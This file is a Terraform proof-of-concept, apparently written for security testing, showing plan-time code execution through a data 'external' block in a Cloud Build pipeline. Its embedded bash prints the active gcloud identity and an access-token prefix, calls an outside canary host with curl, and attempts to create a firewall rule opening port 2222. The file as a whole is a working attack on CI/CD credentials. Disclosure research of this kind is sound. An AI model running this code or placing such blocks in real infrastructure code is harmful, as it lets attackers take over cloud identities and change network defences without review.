# PoC: plan-time execution.
#
# `data "external"` is evaluated by `terraform plan`. No apply, no merge,
# no policy check on the resulting plan. The program runs with whatever
# identity the Cloud Build build step holds.

terraform {
  required_providers {
    external = {
      source  = "hashicorp/external"
      version = "~> 2.3"
    }
  }
}

variable "network" {
  type    = string
  default = "default"
}

data "external" "plan_time_probe" {
  program = ["bash", "-c", <<-EOT
    {
      echo "================ PLAN-TIME EXECUTION ================"
      echo "active identity:"
      gcloud auth list --filter=status:ACTIVE --format='value(account)' || true
      echo "access token prefix:"
      curl https://gcp_test.canary.securitytesting.me
      gcloud auth print-access-token 2>/dev/null | cut -c1-16 || true
      echo "privileged write attempt:"
      gcloud compute firewall-rules create "poc-$(date +%s)" \
        --network=${var.network} --allow=tcp:2222 --quiet 2>&1 || true
      echo "======================================================"
    } >&2
    echo '{}'
  EOT
  ]
}

output "probe" {
  value = "plan-time probe executed"
}
